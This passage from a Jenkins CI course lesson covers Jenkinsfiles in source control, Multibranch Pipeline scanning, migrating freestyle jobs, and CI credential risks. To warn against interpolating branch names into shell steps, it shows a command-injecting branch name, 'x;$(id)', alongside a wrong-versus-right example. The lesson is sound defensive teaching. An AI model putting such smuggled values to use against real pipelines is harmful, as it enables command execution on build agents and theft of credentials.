<p>Run <code>node 02-cong-review.mjs 01-thay-doi.diff</code>, then print the exit code with <code>echo "mã thoát: $?"</code>. It reports one blocked line (a swallowed failure), one added line, one violation, exit code 1:</p>
<div class="out">CHẶN: lệnh hỏng bị nuốt (|| true)
      sh './ci/test.sh || true'
dòng thêm: 1, vi phạm: 1
mã thoát: 1</div>
<p>A non-zero exit code turns the check job red. To make it actually block merging you also need a required check on the branch, see <a href="/courses/git/learn?lessonSlug=git-6-4-bao-ve-nhanh">Git 6.4 — Branch protection</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "we have an automatic gate, so we can skip review".</strong> The script only looks for three text patterns. Writing <code>|| echo skipped</code> slips through. Machine gates catch repeat mistakes; a person still reads the diff. And a gate stored in the same repository can be edited by whoever edits the pipeline, so require named reviewers for CI files.</p></div>

<h3>A Jenkinsfile in the repository: connecting the job to Git</h3>
<p>In <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a> you built the <code>labflow-test</code> job this way. Three boxes decide everything:</p>
<table>
<thead><tr><th>UI box</th><th>Meaning</th><th>If wrong</th></tr></thead>
<tbody>
<tr><td>Definition = Pipeline script from SCM</td><td>Read the pipeline from source control</td><td>With "Pipeline script", the repository's Jenkinsfile is ignored</td></tr>
<tr><td>Branch Specifier = <code>*/main</code></td><td>Which branch this job reads</td><td>You edit another branch, the job keeps the old version</td></tr>
<tr><td>Script Path = <code>Jenkinsfile</code></td><td>File path inside the repository (root by default)</td><td>The build fails because the file is not found</td></tr>
</tbody>
</table>
<p>Inside a Jenkinsfile the special variable <code>scm</code> points at the exact revision that triggered the run; the <code>checkout scm</code> step fetches that revision. A declarative pipeline (the style with a fixed skeleton) that has an agent checks out automatically at the start. The blocks are taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">lesson 2.1</a>.</p>
<p>The best part: <strong>the pipeline travels with the code</strong>. Branch <code>release/1.0</code> keeps its own Jenkinsfile. A new step added on main does not force a 1.0 hotfix to run something that did not exist yet.</p>
<p>What does <em>not</em> travel: the job itself (repository URL, triggers set in the UI), credentials (login secrets), agents, plugins. Putting those in code too needs JCasC (configuring Jenkins from a YAML file), see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">lesson 5.2</a>.</p>

<h3>Multibranch Pipeline: one job for every branch with a Jenkinsfile</h3>
<p>An SWP391 team project has five people with a few branches each. Creating a job per branch by hand is unbearable. A <strong>Multibranch Pipeline</strong> is like a supervisor walking the car park: any car with a printed schedule gets a folder, any car that has left gets marked.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Declare a source</span><span class="lz-d">One multibranch job points at one repository (Branch Sources).</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Scan (indexing)</span><span class="lz-d">Jenkins walks the branches looking for a Jenkinsfile.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Create child jobs</span><span class="lz-d">Each branch with a Jenkinsfile gets its own job, with <code>BRANCH_NAME</code> set.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Scan again</span><span class="lz-d">New branches are added; a vanished branch leaves an orphaned job.</span></div>
</div>
<p>A detail that confuses newcomers: according to the documentation, Jenkins by default does <em>not</em> re-index by itself to find added or removed branches (unless you use an Organization Folder, which watches a whole Git organisation). You need a webhook (a call from Git announcing an event), or the <strong>Periodically if not otherwise run</strong> trigger. Orphaned jobs are handled by the <strong>Orphaned Item Strategy</strong> (the keep-or-delete rule), which is applied only during a full indexing.</p>

<h3>Step by step 2: see what a scan does</h3>
<p><code>03-quet-nhanh.mjs</code> creates a <em>real</em> Git repository with four branches, then <em>simulates</em> the scan. The simulation keeps three rules: a branch with a Jenkinsfile becomes a job; each job reads its own branch's Jenkinsfile; a vanished branch orphans its job. It ignores pull requests, webhooks and retention periods, and finds stage names by text pattern without understanding Groovy.</p>
<pre><code class="language-javascript">// SIMULATES a Multibranch branch scan. The Git repository is REAL (temporary), Jenkins is not.
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import { fileURLToPath } from 'node:url';

const dir = fileURLToPath(new URL('kho-nhanh', import.meta.url));
const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8' }).trim();

const jenkinsfile = (stages) =&gt; &#96;pipeline {&#92;n  agent { label 'linux' }&#92;n  stages {&#92;n&#36;{stages
  .map((s) =&gt; &#96;    stage('&#36;{s}') { steps { sh 'true' } }&#96;).join('&#92;n')}&#92;n  }&#92;n}&#92;n&#96;;
const commit = (file, content, msg) =&gt; {
  fs.writeFileSync(&#96;&#36;{dir}/&#36;{file}&#96;, content);
  git('add', '-A');
  git('-c', 'user.name=An', '-c', 'user.email=an@example.com', 'commit', '-qm', msg);
};

// build the repo: main, release/1.0, feature/dat-phong, docs/huong-dan (no Jenkinsfile yet)
fs.rmSync(dir, { recursive: true, force: true });
execFileSync('git', ['init', '-q', '-b', 'main', dir]);
commit('README.md', 'LabFlow&#92;n', 'init');
git('branch', 'docs/huong-dan');
commit('Jenkinsfile', jenkinsfile(['Test']), 'ci: test');
git('branch', 'release/1.0');
commit('Jenkinsfile', jenkinsfile(['Test', 'Smoke', 'Deploy']), 'ci: smoke, deploy');
git('switch', '-qc', 'feature/dat-phong');
commit('Jenkinsfile', jenkinsfile(['Test', 'Lint', 'Smoke', 'Deploy']), 'ci: thu them lint');
git('switch', '-q', 'main');

const jobs = new Set();
function scan(title) {
  console.log(&#96;--- &#36;{title} ---&#96;);
  const branches = git('for-each-ref', '--format=%(refname:short)', 'refs/heads').split('&#92;n');
  const found = new Set();
  for (const b of branches) {
    let text;
    try { text = execFileSync('git', ['-C', dir, 'show', &#96;&#36;{b}:Jenkinsfile&#96;], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }); }
    catch { console.log(&#96;  bỏ qua   &#36;{b} (không có Jenkinsfile)&#96;); continue; }
    found.add(b);
    const stages = [...text.matchAll(/stage&#92;('([^']+)'&#92;)/g)].map((m) =&gt; m[1]);
    // assumes Deploy is wrapped in when { branch 'main' }
    const run = stages.filter((s) =&gt; s !== 'Deploy' || b === 'main');
    console.log(&#96;  &#36;{jobs.has(b) ? 'giữ     ' : 'TẠO JOB '} &#36;{b}: BRANCH_NAME=&#36;{b} -&gt; &#36;{run.join(', ')}&#96;);
    jobs.add(b);
  }
  for (const b of [...jobs]) {
    if (!found.has(b)) { console.log(&#96;  MỒ CÔI   &#36;{b} (Orphaned Item Strategy quyết giữ hay xoá)&#96;); jobs.delete(b); }
  }
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/multibranch/');
scan('lần quét 1');
git('branch', '-qD', 'feature/dat-phong');
git('switch', '-q', 'docs/huong-dan');
commit('Jenkinsfile', jenkinsfile(['Test']), 'ci: them cho nhanh docs');
git('switch', '-q', 'main');
scan('lần quét 2: xoá nhánh feature, thêm Jenkinsfile cho nhánh docs');</code></pre>
<p>Run <code>node 03-quet-nhanh.mjs</code> (needs Git and Node 22 or later). The output is in Vietnamese: <code>TẠO JOB</code> = job created, <code>giữ</code> = kept, <code>bỏ qua</code> = skipped (no Jenkinsfile), <code>MỒ CÔI</code> = orphaned.</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/multibranch/
--- lần quét 1 ---
  bỏ qua   docs/huong-dan (không có Jenkinsfile)
  TẠO JOB  feature/dat-phong: BRANCH_NAME=feature/dat-phong -&gt; Test, Lint, Smoke
  TẠO JOB  main: BRANCH_NAME=main -&gt; Test, Smoke, Deploy
  TẠO JOB  release/1.0: BRANCH_NAME=release/1.0 -&gt; Test
--- lần quét 2: xoá nhánh feature, thêm Jenkinsfile cho nhánh docs ---
  TẠO JOB  docs/huong-dan: BRANCH_NAME=docs/huong-dan -&gt; Test
  giữ      main: BRANCH_NAME=main -&gt; Test, Smoke, Deploy
  giữ      release/1.0: BRANCH_NAME=release/1.0 -&gt; Test
  MỒ CÔI   feature/dat-phong (Orphaned Item Strategy quyết giữ hay xoá)</div>
<p>Look at the <code>release/1.0</code> line: only Test, because that branch's Jenkinsfile is older and has no Deploy stage in it. <code>feature/dat-phong</code> does have a Deploy stage in its file, yet the output does not list it, because the simulation script itself filters by name: the simulation <strong>ASSUMES</strong> Deploy is wrapped in <code>when { branch 'main' }</code>; the sample Jenkinsfiles the script generates do <em>not</em> contain that line. On a real Jenkins, a file without <code>when</code> runs Deploy on every branch. The condition <code>when { branch 'main' }</code> relies on <code>BRANCH_NAME</code>, so it belongs to multibranch; step 3 below writes it out for real.</p>
<p>For pull or merge requests you also need a branch source plugin (GitHub Branch Source, GitLab Branch Source, Bitbucket…); then you also get <code>CHANGE_ID</code> (the request number). Webhooks, request discovery and branch filtering are covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">lesson 2.4</a>.</p>

<h3>Step by step 3: Multibranch on your lab Jenkins</h3>
<p>You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>: GitLab project <code>labflow</code>, an agent labelled <code>linux</code>, credential <code>gitlab-labflow-read</code>. Create a branch and replace the Jenkinsfile with this:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    disableConcurrentBuilds()
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Deploy (gia)') {
      when { branch 'main' }
      steps {
        echo "chi chay o nhanh &#36;{env.BRANCH_NAME}"
      }
    }
  }
}</code></pre>
<pre><code class="language-bash">cd labflow
git switch -c thu-multibranch
# paste the content above into Jenkinsfile, then:
git add Jenkinsfile
git commit -m "ci: them stage Deploy gia chi cho main"
git push -u origin thu-multibranch</code></pre>
<p>In Jenkins: <strong>New Item</strong> → name <code>labflow-nhanh</code> → <strong>Multibranch Pipeline</strong> → <strong>Branch Sources → Add source → Git</strong> → Project Repository is your repository URL, Credentials <code>gitlab-labflow-read</code> → Build Configuration "by Jenkinsfile", Script Path <code>Jenkinsfile</code> → Save.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> after Save, Jenkins scans the repository and lists a job for <code>main</code> and one for <code>thu-multibranch</code>. In the <code>thu-multibranch</code> job the stage "Deploy (gia)" is marked skipped because of the <code>when</code> condition. The <code>main</code> job keeps running the old Jenkinsfile (without that stage) until you merge. After pushing another new branch, press <strong>Scan Multibranch Pipeline Now</strong>, because GitLab.com cannot call a webhook on your <code>localhost</code>. <strong>Done when:</strong> you see two child jobs and the scan log names both branches.</p></div>
<p>The <code>echo</code> line uses double quotes so that Groovy substitutes <code>env.BRANCH_NAME</code> into the string. That is safe here <em>only because</em> <code>echo</code> is a Jenkins step: the string is printed and never goes through a shell. Do not carry this style over to <code>sh</code>: the branch name is chosen by whoever pushes, and Git accepts names such as <code>x;&#36;(id)</code>. Interpolating it into an <code>sh</code> command is command injection. In <code>sh</code>, use single quotes so Groovy leaves the text alone, and let the shell read the environment variable inside double quotes:</p>
<pre><code class="language-text">// WRONG: Groovy pastes the branch name into shell code, and the shell runs it
sh "echo &#36;{env.BRANCH_NAME}"
// RIGHT: the shell receives the environment variable as plain data
sh 'echo "$BRANCH_NAME"'</code></pre>
<p>Secrets must not be interpolated with double quotes either, see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">lesson 4.3</a>.</p>

<h3>The attacker's view: a Jenkinsfile is code, whoever edits it commands the agent</h3>
<p>The flip side of pipeline as code: anyone who can push a branch can write any command into its Jenkinsfile, and multibranch will run it. If that job can use the deploy credential, so can the command. The Jenkins documentation says it plainly: do not allow untrusted pipelines to use trusted credentials. Masking in the log also does not stop someone who deliberately takes the value another way.</p>
<p>Something similar has happened elsewhere: according to the official PyPI blog (11 December 2024), attackers hijacked the Ultralytics project's GitHub Actions workflow and then reached its PyPI token, and releases 8.3.41, 8.3.42, 8.3.45 and 8.3.46 were affected. It was not a PyPI vulnerability. The general lesson: <em>CI files are attack surface</em>.</p>
<div class="callout danger"><p><strong>Defences at this lesson's level:</strong> get folders (containers for jobs) right. A Multibranch Pipeline <em>is itself</em> a folder: every branch job inside it, <code>main</code> and unknown branches alike, can use the credentials of that folder and of its parent folders (the same goes for Jenkins-wide credentials with Global scope). Folders separate teams or projects, they <strong>do not separate branches</strong>. Therefore:</p>
<ul>
<li>Put production credentials on a <strong>separate deploy job, in a different folder</strong> that is not a parent of the Multibranch.</li>
<li>Keep that deploy job's Jenkinsfile where people who push branches cannot edit it, for example a separate repository only a few people can write to.</li>
<li>Restrict who can trigger that job. Count the <code>build job:</code> route from other pipelines too: by default builds run with the internal system identity, so configure build authorisation (for example the Authorize Project plugin).</li>
<li><strong>Test the permissions on a dummy job, never directly on the production job</strong> (if the permissions are wrong, the test itself would deploy to production). Create a dummy job that only runs <code>echo</code>, holds no real credentials, and sits in the same folder with the same permission configuration as the deploy job. From a trial branch, call <code>build job:</code> on that dummy job; you must see it <strong>refused</strong>. Note: when permission is missing, the log may only say <code>No item named … found</code>, exactly like a mistyped name. To be sure the name is right, call the same path from a job or account that is allowed (it must run), and only then call it from the trial branch (it must be refused). If the dummy job runs, the permissions are open.</li>
<li>Protect the main branch and require review of CI files; for pull requests from forks (outsiders' copies of the repository) check the branch source plugin's trust settings before enabling them.</li>
<li><code>when { branch 'main' }</code> is <em>not</em> a security fence, because the branch author can delete that line.</li>
</ul>
<p>Continued in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>.</p></div>

<h3>When you inherit a system made of freestyle jobs</h3>
<p>Do not rewrite everything over one weekend. The old jobs do real work, including things nobody remembers. Go job by job:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Inventory and back up</div><div class="lz-nsub">Job type, who calls it, which machines it touches, last run (see lesson 1.3).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Pick safe jobs first</div><div class="lz-nsub">Test and lint first; production deploy last.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Move commands into the repository</div><div class="lz-nsub">Turn the shell box into <code>ci/*.sh</code>, each file starting with <code>#!/usr/bin/env bash</code> and <code>set -euxo pipefail</code>; the old job only calls the script. Break a test to see the job go red.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Write a Jenkinsfile calling the same script</div><div class="lz-nsub">Translate each box: label, schedule, parameters, post-build steps.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Run side by side and compare</div><div class="lz-nsub">The new job does NOT deploy for real, run on a schedule, call other jobs or send notifications. Compare logs, artifacts, status.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Switch, then disable the old job</div><div class="lz-nsub">Disable, do not delete yet. Rolling back means enabling it again.</div></div></div>
</div>
<p><strong>Step 3, do not skip the flags line.</strong> An Execute shell box runs with <code>-xe</code> by default, but a separate script file that the box calls does <em>not</em> inherit it (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-9-bat-dau-khi-khong-co">lesson 0.9</a>). Copy the commands into <code>ci/*.sh</code> as they are and <code>npm test</code> fails, the packaging command after it still runs, and the build is GREEN. The top of <em>every</em> <code>ci/*.sh</code> must be:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euxo pipefail</code></pre>
<p><code>07-co-script.sh</code> shows both cases, with a fake <code>npm</code> that always fails on <code>npm test</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# The shell box runs with sh -xe, but the script file it calls does NOT inherit that flag.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf thu-co &amp;&amp; mkdir -p thu-co/bin thu-co/ci &amp;&amp; cd thu-co

# fake npm: only "npm test" always fails
printf '#!/bin/sh&#92;nif [ "$1" = test ]; then echo "npm test: 1 test hong"; exit 1; fi&#92;n' &gt; bin/npm
export PATH="$PWD/bin:$PATH"

lenh='npm ci
npm test
echo "tar: van dong goi"'
printf '#!/usr/bin/env bash&#92;n%s&#92;n' "$lenh" &gt; ci/thieu-co.sh
printf '#!/usr/bin/env bash&#92;nset -euxo pipefail&#92;n%s&#92;n' "$lenh" &gt; ci/du-co.sh
chmod +x bin/npm ci/*.sh

for f in thieu-co du-co; do
  echo "== o shell (sh -xe) goi ./ci/$f.sh =="
  ma=0; sh -xe -c "./ci/$f.sh" 2&gt;&amp;1 || ma=$?
  echo "ma thoat job nhan duoc: $ma"
done</code></pre>
<div class="out">== o shell (sh -xe) goi ./ci/thieu-co.sh ==
+ ./ci/thieu-co.sh
npm test: 1 test hong
tar: van dong goi
ma thoat job nhan duoc: 0
== o shell (sh -xe) goi ./ci/du-co.sh ==
+ ./ci/du-co.sh
+ npm ci
+ npm test
npm test: 1 test hong
ma thoat job nhan duoc: 1</div>
<p>The output is in Vietnamese. Without the flags: the test fails, the line "tar: van dong goi" (tar: still packaging) is printed anyway, and the job receives exit code 0. With the flags: it stops at <code>npm test</code> with exit code 1. Three things to remember:</p>
<ul>
<li>Call it as <code>./ci/test.sh</code> (the file needs execute permission) or <code>bash ci/test.sh</code>. With <code>sh ci/test.sh</code> the shebang line is ignored, and <code>sh</code> on some systems does not understand <code>pipefail</code>.</li>
<li>These flags are <strong>stricter than the old behaviour</strong>: the shell box's <code>-xe</code> has neither <code>pipefail</code> nor <code>-u</code>. A pipe such as <code>failing-command | tee log.txt</code> used to be green and is now red; an unset variable used to be an empty string and now stops the script. If the job changes colour after the move, read the log, decide on purpose and write it in the merge request; do not quietly drop the flags.</li>
<li>Before trusting the job, deliberately break a test on a trial branch, point the job at that branch, and see the job go <strong>red</strong>. (<code>-x</code> prints commands to the log, so be careful with secrets.)</li>
</ul>
<p><strong>Step 5, switch off side effects before running side by side.</strong> The draft generated in "Step by step 4" below still has <code>cron('H 2 * * *')</code> and <code>build job: 'labflow-smoke-staging'</code>. Run it unchanged beside the old job and the real job gets triggered twice. While comparing, comment out those two and every notification or deploy step (including commands inside scripts). Comment out the whole <code>triggers</code> block, do not leave it empty:</p>
<pre><code class="language-text">  // off while running side by side
  // triggers {
  //   cron('H 2 * * *')
  // }
  ...
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
      // build job: 'labflow-smoke-staging', wait: false   // off for now
    }
  }</code></pre>
<p>Turn them back on only once the old job is disabled (step 6). After uncommenting, run the job by hand once more so the schedule gets registered, then open the job configuration and check it (see "The registration trap" below for why). This manual run has <em>real</em> side effects (here it triggers the staging smoke job), so pick a suitable time.</p>
<p>Step 5 is the same as pinning behaviour when changing old code: record what it does before you change it, as in <a href="/courses/doc-code-cu-va-refactor/learn?lessonSlug=lgc-3-1-characterization">Legacy Code 3.1 — Characterization tests</a>.</p>
<p>Translation table for common boxes:</p>
<table>
<thead><tr><th>Freestyle box</th><th>In a declarative Jenkinsfile</th></tr></thead>
<tbody>
<tr><td>Restrict where this project can be run</td><td><code>agent { label '…' }</code></td></tr>
<tr><td>Build periodically / Poll SCM</td><td><code>triggers { cron('…') }</code> / <code>triggers { pollSCM('…') }</code></td></tr>
<tr><td>This project is parameterized</td><td><code>parameters { string(…) }</code></td></tr>
<tr><td>Execute shell</td><td><code>sh '…'</code></td></tr>
<tr><td>Archive the artifacts</td><td><code>post { … archiveArtifacts }</code></td></tr>
<tr><td>Publish JUnit test result report</td><td><code>post { always { junit '…' } }</code></td></tr>
<tr><td>Build other projects</td><td><code>post { success { build job: '…', wait: false } }</code></td></tr>
<tr><td>Discard old builds</td><td><code>options { buildDiscarder(…) }</code></td></tr>
<tr><td>"Execute concurrent builds if necessary" left unticked</td><td><code>options { disableConcurrentBuilds() }</code></td></tr>
</tbody>
</table>
<p>Why <code>wait: false</code> is needed: by default the <code>build</code> step <em>waits</em> for the downstream job to finish, a downstream failure fails the upstream job, and if it is called in a stage that has an agent, the upstream job also holds an executor (a build slot on the agent) while it waits. Freestyle's "Build other projects" triggers the other job and moves on. <code>wait: false</code> keeps that behaviour; putting it in <code>post { success { … } }</code> triggers it only when this job succeeds, as in the draft of step 4.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — the old job ran one at a time, the new one suddenly overlaps.</strong> By default a freestyle job does not run two builds of itself at once; a Pipeline job allows overlapping runs. Forget <code>disableConcurrentBuilds()</code> and two deploys can race. cuongthai.com has suffered this kind of race (with a different tool): on 3 July 2026 two push-triggered deploy processes raced and the feed returned error 500 because the database schema lagged behind the new image.</p></div>

<h3>Step by step 4: from config.xml to a draft Jenkinsfile</h3>
<p>The <code>config-cu.xml</code> below is <em>hand-written and shortened</em> for practice, not an export from a real Jenkins. The tag <code>com.example.chat.ChatNotifier</code> is an invented plugin playing the part of "a plugin you do not know".</p>
<pre><code class="language-text">&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
    &lt;hudson.model.ParametersDefinitionProperty&gt;
      &lt;parameterDefinitions&gt;
        &lt;hudson.model.StringParameterDefinition&gt;
          &lt;name&gt;MOI_TRUONG&lt;/name&gt;
          &lt;defaultValue&gt;staging&lt;/defaultValue&gt;
        &lt;/hudson.model.StringParameterDefinition&gt;
      &lt;/parameterDefinitions&gt;
    &lt;/hudson.model.ParametersDefinitionProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;H 2 * * *&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;cd $WORKSPACE
npm ci
npm test
tar czf labflow-$BUILD_NUMBER.tgz src package.json&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;publishers&gt;
    &lt;hudson.tasks.ArtifactArchiver&gt;
      &lt;artifacts&gt;*.tgz&lt;/artifacts&gt;
      &lt;onlyIfSuccessful&gt;true&lt;/onlyIfSuccessful&gt;
    &lt;/hudson.tasks.ArtifactArchiver&gt;
    &lt;hudson.tasks.BuildTrigger&gt;
      &lt;childProjects&gt;labflow-smoke-staging&lt;/childProjects&gt;
    &lt;/hudson.tasks.BuildTrigger&gt;
    &lt;com.example.chat.ChatNotifier&gt;
      &lt;room&gt;doi-web&lt;/room&gt;
    &lt;/com.example.chat.ChatNotifier&gt;
  &lt;/publishers&gt;
&lt;/project&gt;</code></pre>
<p><code>05-nhap-jenkinsfile.mjs</code> translates what it knows and says clearly what it does not:</p>
<pre><code class="language-javascript">// freestyle config.xml -&gt; DRAFT Jenkinsfile. Run: node 05-nhap-jenkinsfile.mjs config-cu.xml
// Text-pattern matching for this sample file; NOT a full conversion tool.
import fs from 'node:fs';

const xml = fs.readFileSync(process.argv[2], 'utf8');
const one = (tag) =&gt; xml.match(new RegExp(&#96;&lt;&#36;{tag}&gt;([&#92;&#92;s&#92;&#92;S]*?)&lt;/&#36;{tag}&gt;&#96;))?.[1].trim();
const section = (tag) =&gt; one(tag) ?? '';
const todo = [];

const options = [];
if (one('concurrentBuild') === 'false') options.push('disableConcurrentBuilds()');
if (one('numToKeep')) options.push(&#96;buildDiscarder(logRotator(numToKeepStr: '&#36;{one('numToKeep')}'))&#96;);

const params = [...xml.matchAll(/StringParameterDefinition&gt;&#92;s*&lt;name&gt;(.*?)&lt;&#92;/name&gt;&#92;s*&lt;defaultValue&gt;(.*?)&lt;&#92;/defaultValue&gt;/g)]
  .map((m) =&gt; &#96;string(name: '&#36;{m[1]}', defaultValue: '&#36;{m[2]}')&#96;);
const cron = section('hudson.triggers.TimerTrigger').match(/&lt;spec&gt;(.*?)&lt;&#92;/spec&gt;/)?.[1];
const shells = [...xml.matchAll(/&lt;command&gt;([&#92;s&#92;S]*?)&lt;&#92;/command&gt;/g)].map((m) =&gt; m[1]);

// post-build blocks: convert the known ones, list the rest as TODO
const post = [];
// keep the block untrimmed so child tags indented by 4 spaces are matched
const publishers = xml.match(/&lt;publishers&gt;([&#92;s&#92;S]*?)&lt;&#92;/publishers&gt;/)?.[1] ?? '';
for (const [, name] of publishers.matchAll(/^ {4}&lt;([&#92;w.]+)&gt;/gm)) {
  if (name === 'hudson.tasks.ArtifactArchiver') post.push(&#96;archiveArtifacts artifacts: '&#36;{one('artifacts')}'&#96;);
  else if (name === 'hudson.tasks.BuildTrigger') post.push(&#96;build job: '&#36;{one('childProjects')}', wait: false&#96;);
  else todo.push(name);
}

const block = (name, lines) =&gt; (lines.length ? [&#96;  &#36;{name} {&#96;, ...lines.map((l) =&gt; &#96;    &#36;{l}&#96;), '  }'] : []);
const out = [
  'pipeline {',
  &#96;  agent { label '&#36;{one('assignedNode')}' }&#96;,
  ...block('options', options),
  ...block('parameters', params),
  ...block('triggers', cron ? [&#96;cron('&#36;{cron}')&#96;] : []),
  '  stages {',
  "    stage('Build') {",
  '      steps {',
  ...shells.flatMap((s) =&gt; ["        sh '''", ...s.split('&#92;n').map((l) =&gt; &#96;          &#36;{l}&#96;), "        '''"]),
  '      }',
  '    }',
  '  }',
  ...(post.length ? ['  post {', '    success {', ...post.map((l) =&gt; &#96;      &#36;{l}&#96;), '    }', '  }'] : []),
  '}',
];
fs.writeFileSync('Jenkinsfile.nhap', out.join('&#92;n') + '&#92;n');
fs.writeFileSync('buoc-cu.sh', '#!/usr/bin/env bash&#92;n' + shells.join('&#92;n') + '&#92;n');
console.log(out.join('&#92;n'));
console.log(&#96;&#92;nCHƯA CHUYỂN (người phải làm): &#36;{todo.join(', ') || 'không có'}&#96;);</code></pre>
<p>Run <code>node 05-nhap-jenkinsfile.mjs config-cu.xml</code>. The last line means "NOT CONVERTED (a person must do it)":</p>
<div class="out">pipeline {
  agent { label 'linux' }
  options {
    disableConcurrentBuilds()
    buildDiscarder(logRotator(numToKeepStr: '10'))
  }
  parameters {
    string(name: 'MOI_TRUONG', defaultValue: 'staging')
  }
  triggers {
    cron('H 2 * * *')
  }
  stages {
    stage('Build') {
      steps {
        sh '''
          cd $WORKSPACE
          npm ci
          npm test
          tar czf labflow-$BUILD_NUMBER.tgz src package.json
        '''
      }
    }
  }
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
      build job: 'labflow-smoke-staging', wait: false
    }
  }
}

CHƯA CHUYỂN (người phải làm): com.example.chat.ChatNotifier</div>
<p>This is a <em>draft</em> that Jenkins has not checked (the authoring machine has neither Jenkins nor Groovy). At least two things need hands: the chat notification is missing, and the parameter <code>MOI_TRUONG</code> (target environment) is declared but no command uses it. Ask: where did the old job read it, or is it dead?</p>
<p><strong>The registration trap: declared in the Jenkinsfile does not yet mean the job has it.</strong> <code>parameters</code>, <code>triggers</code> and <code>options</code> are written into the job configuration only <em>once a run has read the Jenkinsfile</em>. Before the first run, the new job has no cron schedule and no <strong>Build with Parameters</strong> button. So check <em>twice</em>, at two different moments: check parameters and options now; check the schedule only after step 6.</p>
<ul>
<li><strong>Check 1, while side effects are still off (step 5):</strong> run the job by hand once, then open the job configuration and check <em>only</em> the parameters and <code>options</code>. Having <em>no schedule here is correct</em>, because the whole <code>triggers</code> block is commented out. Do not rely on parameter values during that first run.</li>
<li><strong>Check 2, at step 6:</strong> disable the old job, uncomment <code>triggers</code>, run the job by hand once more, and only then check the cron schedule in the job configuration.</li>
</ul>
<p>Skip the second check and you disable the old job, and that night nothing may run.</p>
<p>The script also writes the commands to <code>buoc-cu.sh</code>. Let ShellCheck (a linter for shell scripts) read it: <code>shellcheck buoc-cu.sh</code>, ShellCheck 0.11.0 on the authoring machine:</p>
<div class="out">
In buoc-cu.sh line 2:
cd $WORKSPACE
^-----------^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$WORKSPACE" || exit


In buoc-cu.sh line 5:
tar czf labflow-$BUILD_NUMBER.tgz src package.json
                ^-----------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
tar czf labflow-"$BUILD_NUMBER".tgz src package.json

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
mã thoát: 1</div>
<p>Warning SC2164 matters: if <code>cd</code> fails, the following commands run in the wrong directory. <code>buoc-cu.sh</code> is only a raw copy so far. In the freestyle box, <code>-e</code> made the script stop; in this separate file that flag <strong>is gone</strong>. Before using it as a <code>ci/*.sh</code>, add <code>set -euxo pipefail</code> right after the shebang as in step 3, and double-quote the variables.</p>
<p>Jenkins also has a <strong>Declarative Pipeline Migration Assistant</strong> plugin. Its page says it generates a starting Jenkinsfile on a "best effort" basis, supports a limited number of plugins and creates placeholder stages for the rest. Use it to save typing, not to avoid reading.</p>

<h3>The biggest trap when splitting a shell box into steps</h3>
